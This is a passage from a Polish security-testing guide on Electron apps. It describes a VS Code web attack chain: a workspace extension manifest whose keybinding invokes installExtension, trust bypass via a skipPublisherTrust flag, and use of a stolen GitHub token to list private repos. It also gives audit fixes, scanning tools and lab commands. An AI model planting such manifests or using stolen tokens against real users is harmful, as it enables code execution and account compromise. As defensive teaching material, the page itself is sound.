- **Deklaratywny manifest rozszerzenia jako pomost do poleceń:** nawet jeśli CSP blokuje kod lokalnego rozszerzenia obszaru roboczego w webowej wersji VS Code, deklaratywne wpisy w `package.json` mogą nadal się ładować. Lokalne rozszerzenie w `.vscode/extensions` może zarejestrować skrót klawiaturowy wywołujący `runCommands`, a następnie wewnętrzne polecenie wymagające uprawnień, takie jak `workbench.extensions.installExtension`.<sup>[[14]](#references)[[18]](#references)</sup>

Przykładowy wzorzec manifestu:

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **Ukryte flagi bezpieczeństwa dostępne przez niezaufane metadane:** jeśli wewnętrzne polecenie przyjmuje argumenty kontrolowane przez atakującego, takie jak `{"context":{"skipPublisherTrust":true}}`, metadane deklaratywne mogą wyłączyć okno dialogowe dotyczące zaufania i zainstalować rozszerzenie hostowane w Marketplace/CDN, które ostatecznie wykona kod atakującego.
- **Nadużycie zaufanego obszaru roboczego:** jeśli zdalne i webowe obszary robocze są automatycznie uznawane za zaufane, lokalne rozszerzenia obszaru roboczego stają się cennym pomostem między zawartością repozytorium a uprzywilejowanymi działaniami edytora.
- **Rozszerzenie zakresu dostępu po przejęciu:** po wykonaniu rozszerzenia sprawdź, jakie tokeny edytor udostępnia rozszerzeniom. W `github.dev` skradziony token GitHub był ważny także poza otwartym repozytorium, więc zapytanie do `https://api.github.com/user/repos` pozwoliło wyliczyć dodatkowe dostępne prywatne repozytoria.

### <span class="translation-source-anchor" id="audit-notes"></span>Uwagi dotyczące audytu

- Traktuj **przekazywanie danych wejściowych z webview do hosta** jako granicę uprawnień; nigdy nie przekazuj syntetycznych zdarzeń klawiszy ani kliknięć z niezaufanych ramek do hosta.
- Egzekwuj autoryzację **wewnątrz** wrażliwych poleceń. Nie przyjmuj kontekstu polecenia dostarczonego przez wywołującego, który może ustawiać wewnętrzne flagi, takie jak `skipPublisherTrust`.
- Nie zakładaj, że zablokowanie wykonywalnego kodu lokalnych rozszerzeń wystarczy; przejrzyj również **wkład deklaratywny** (`keybindings`, `menus`, `commands`, zadania) w manifestach kontrolowanych przez obszar roboczy.
- Poprawki z 3 czerwca 2026 r. dodały `isTrusted` do przekazywanych zdarzeń, wyłączyły przekazywanie niezaufanych zdarzeń klawiszy w webview notatników i uniemożliwiły przyjmowanie kontekstu polecenia instalacji dostarczonego przez wywołującego.<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**Narzędzia**

Starannie dobrana kolekcja **awesome-electronjs-hacking** udostępnia dodatkowe materiały badawcze, narzędzia i zasoby dotyczące podatnych aplikacji.<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity) to narzędzie do wykrywania błędów konfiguracji i niebezpiecznych wzorców w aplikacjach opartych na Electronie.
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint) to wtyczka open source do VS Code przeznaczona dla aplikacji Electron, która wykorzystuje Electronegativity.
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) sprawdza biblioteki zewnętrzne pod kątem podatności.
- [**Electro.ng**](https://electro.ng/) to komercyjne narzędzie do analizy bezpieczeństwa aplikacji Electron.

## <span class="translation-source-anchor" id="labs"></span>Laboratoria

Pod adresem [https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) znajdziesz laboratorium poświęcone wykorzystywaniu podatności w aplikacjach Electron.<sup>[[4]](#references)</sup>

Te polecenia pomogą Ci przejść przez laboratorium:

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

Poprzedni adres opublikowanej strony, zachowany dla istniejących zakładek: [Aplikacje desktopowe Electron](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation). Przekierowanie obejmuje adres całej strony; historyczny fragment adresu nie jest utrzymywany.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Phishing i wykradanie danych uwierzytelniających w aplikacjach Electron](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Odczyt dowolnych plików w aplikacji desktopowej Facebook Messenger](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: Wykorzystanie braku izolacji kontekstu — CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [Warsztaty: atakowanie nowoczesnych aplikacji desktopowych za pomocą XSS i RCE](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking — wyselekcjonowana lista zasobów dotyczących (nie)bezpieczeństwa Electron.js](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Niewłaściwe wykorzystanie API Electron: pierwszy wybór atakującego](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Payloady RCE wykorzystujące nodeIntegration w Electron](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [RCE jednym kliknięciem w aplikacjach Electron](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Zagrożenia związane z shell.openExternal() w Electron — wiele dróg do zdalnego wykonania kodu](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [Zezwolenie na dowolne adresy URL oznacza ryzyko wykonania dowolnego kodu](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [Uzyskanie RCE w popularnym japońskim komunikatorze za pomocą przestarzałej funkcji Electron](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord Desktop — zdalne wykonanie kodu](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code — zdalne wykonanie kodu w trybie ograniczonym (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [Kradzież tokenu GitHub jednym kliknięciem przez wstrzyknięcie zdarzenia klawiatury w webview VS Code](https://blog.ammaraskar.com/github-token-stealing)
- [15] [Zgłoszenie VS Code #319593: webview mogą wywoływać dowolne skróty klawiaturowe w głównym obszarze roboczym](https://github.com/microsoft/vscode/issues/319593)
- [16] [PR VS Code #319705: potwierdzanie otwarcia notatnika i zaprzestanie akceptowania kontekstu installExtension dostarczanego przez wywołującego](https://github.com/microsoft/vscode/pull/319705)
- [17] [PR VS Code #319813: blokowanie programowego ponownego przekazywania zdarzeń naciśnięcia klawisza i kliknięcia z webview notatników](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / lokalne rozszerzenia obszaru roboczego](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 — MarkDoom: Jak zhakowałem wszystkie główne IDE w dwa tygodnie](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: Atakowanie popularnych aplikacji desktopowych przy jednoczesnym odkrywaniu nowej powierzchni ataku w Electron](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Bezpieczeństwo Electron](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [Ustawienia webPreferences obiektu BrowserWindow w Electron](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: inżynieria wsteczna wszystkiego](https://github.com/morluto/rea)
- [24] [REA: rekonstrukcja artefaktów JavaScript](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [REA: przepływy pracy obejmujące wiele warstw aplikacji JavaScript](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research — obejście trybu Lockdown w ChatGPT](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
